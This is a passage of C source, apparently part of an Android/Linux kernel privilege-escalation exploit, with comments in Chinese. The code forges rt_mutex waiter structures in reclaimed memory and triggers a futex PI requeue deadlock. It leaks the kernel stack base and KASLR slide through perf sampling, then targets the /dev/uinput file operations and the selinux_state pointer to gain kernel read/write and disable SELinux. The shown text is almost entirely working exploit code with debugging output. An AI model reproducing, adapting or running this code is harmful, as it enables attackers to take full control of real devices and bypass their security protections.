    *(uint64_t*)(p+LOCK_OFF+0x08)=fake_w0;    /* waiters.rb_node */
    *(uint64_t*)(p+LOCK_OFF+0x10)=fake_w0;    /* rb_leftmost */
    *(uint64_t*)(p+LOCK_OFF+0x18)=0;          /* owner=NULL */
    /* ★ 坑3: 伪造 waiter (w0) 的 prio 写 1000（超级不优），
     *   保证我们的 W(prio=120) 永远是 top waiter → 触发 [11] 分支 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* w0.__rb_parent_color = 1 (black, no parent) */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x30)=0;            /* w0.task = NULL */
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* w0.lock = fake_lock */
    *(uint64_t*)(p+W0_OFF+0x40)=1000;         /* ★★ w0.prio = 1000 */
    *(uint64_t*)(p+W0_OFF+0x00)=1;            /* fake_waiter 黑节点 */
    *(uint64_t*)(p+W0_OFF+0x08)=0;
    *(uint64_t*)(p+W0_OFF+0x10)=0;
    *(uint64_t*)(p+W0_OFF+0x38)=fake_lock;    /* fake_waiter->lock */
  }
  /* ★ 旧的 2000 次 DGRAM 喷溅已删除：它会在正确的 reclaim 之后
   *   用旧 buf 的内容重新覆盖我们刚回收的页。 */
  printf("sprayed=0 (old spray disabled, using reference reclaim)\n"); fflush(stdout);
  /* EDEADLK */
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  /* ★ 必须等 owner_thread 真正阻塞在 f_chain 上，否则 requeue 成不了环 */
  { int k; char wcbuf[128];
    for (k = 0; k < 3000; k++) {
      char pp[128]; wcbuf[0] = 0;
      snprintf(pp, sizeof pp, "/proc/self/task/%d/wchan", owner_tid);
      FILE *f = fopen(pp, "r");
      if (f) { if (fgets(wcbuf, sizeof wcbuf, f)) { char *nl=strchr(wcbuf,'\n'); if(nl)*nl=0; } fclose(f); }
      if (wcbuf[0] && strcmp(wcbuf, "0") != 0) break;
      usleep(1000);
    }
    printf("OWNER_WCHAN=%s (waited %d ms)\n", wcbuf, k);
    fflush(stdout);
    usleep(50000);   /* ★ 让 A 稳定停在 f_chain 的 rt_mutex 等待上 */
  }
  { int w = 0; while (!waiter_sampled && w < 20000) { usleep(1000); w++; } }
  {   /* ★ perf 采样得到 stack_base → W = stack_base + 0x3CE0 */
      uint64_t sb = perf_stack_base(waiter_tid);
      if (sb) {
        g_W = sb + 0x3CE0ULL;
        printf("PERF stack_base=%#llx  W=%#llx\n",
               (unsigned long long)sb, (unsigned long long)g_W);
        { uint64_t sl = perf_compute_slide();
          g_sel = 0xffffff8009d02af8ULL + sl;
          g_child = 0xffffff800a6f0000ULL + sl;
          {
            const char *tt = getenv("KS_TGT");
            uint64_t tbase = tt ? strtoull(tt, 0, 0) : 0xffffff800a4b3480ULL;
            g_ashslot = tbase + (g_slide ? g_slide : sl);
          }   /* /dev/uinput 的 miscdevice.fops */   /* ★ &selinux_state（写指针：disabled=1）*/
          g_minor = 255;
          printf("PERF misc_list=%#llx minor=%u\n",
                 (unsigned long long)g_sel, g_minor);
          fflush(stdout);
        }
      } else {
        printf("PERF failed to sample waiter_tid=%d -- aborting (g_W=0)\n", waiter_tid);
        fflush(stdout);
        return 1;          /* ★ g_W==0 时绝不能触发链：word13 会写成 -0x30 */
      }
      fflush(stdout);
  }
  usleep(100000);
  {   /* ★ 验证每个线程的 wchan（阻塞在哪个内核函数） */
      DIR *d = opendir("/proc/self/task");
      struct dirent *de;
      int shown = 0;
      while (d && (de = readdir(d)) && shown < 8) {
        if (de->d_name[0] == '.') continue;
        char pg[128]; char wc[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/wchan", de->d_name);
        FILE *wf = fopen(pg, "r");
        if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
        char st[128] = "-";
        snprintf(pg, sizeof pg, "/proc/self/task/%s/stat", de->d_name);
        FILE *sf = fopen(pg, "r");
        if (sf) { if (fgets(st, sizeof st, sf)) { char *p2 = strrchr(st, ')'); if (p2 && p2[1]==' ') memmove(st, p2+2, strlen(p2+2)+1); } fclose(sf); }
        printf("TID %s state=[%.2s] wchan=%s\n", de->d_name, st, wc); fflush(stdout);
        shown++;
      }
      if (d) closedir(d);
  }
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done_edeadlk=1;
  { int w=0; while(!armed && w<30000){ usleep(1000); w++; } }
  usleep(200000);   /* 给 pselect 200ms 进入内核并完成拷贝 */
  printf("forged=%d armed=%d\n",forged,armed); fflush(stdout);
  {   /* ★ 验证 waiter 线程现在阻塞在 pselect6（进内核了） */
      char pg[128]; char wc[128] = "-";
      snprintf(pg, sizeof pg, "/proc/self/task/%d/wchan", waiter_tid);
      FILE *wf = fopen(pg, "r");
      if (wf) { if (fgets(wc, sizeof wc, wf)) { char *nl=strchr(wc,'\n'); if(nl)*nl=0; } fclose(wf); }
      printf("WAITER_WCHAN=%s\n", wc); fflush(stdout);
  }
  /* 紧贴 armed 之后触发，去掉 300ms 睡眠 */
  struct sched_attr_k at;
  for(int i=0;i<8;i++){
    memset(&at,0,sizeof at); at.size=sizeof at; at.sched_policy=SCHED_BATCH;
    at.sched_nice=(i%2)?-5:5; errno=0;
    long sr=syscall(SYS_sched_setattr, waiter_tid, &at, 0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);
  }
  { /* ★ KRW 探测：ashmem 的 f_op 若被改成我们的表，read/write 会呈 configfs 行为 */
    int afd = open("/dev/uinput", O_RDWR);
    printf("UINPUT fd=%d errno=%d\n", afd, errno); fflush(stdout);
    if (afd >= 0) {
      unsigned char rb[16]; errno = 0;
      ssize_t rr = read(afd, rb, sizeof rb);
      printf("UINPUT read=%ld errno=%d\n", (long)rr, errno); fflush(stdout);
      errno = 0;
      ssize_t wr = write(afd, "AAAABBBB", 8);
      printf("UINPUT write=%ld errno=%d\n", (long)wr, errno); fflush(stdout);
      close(afd);
    }
  }
  printf("SURVIVED\n"); fflush(stdout);
  sleep(2);
  return 0;
}
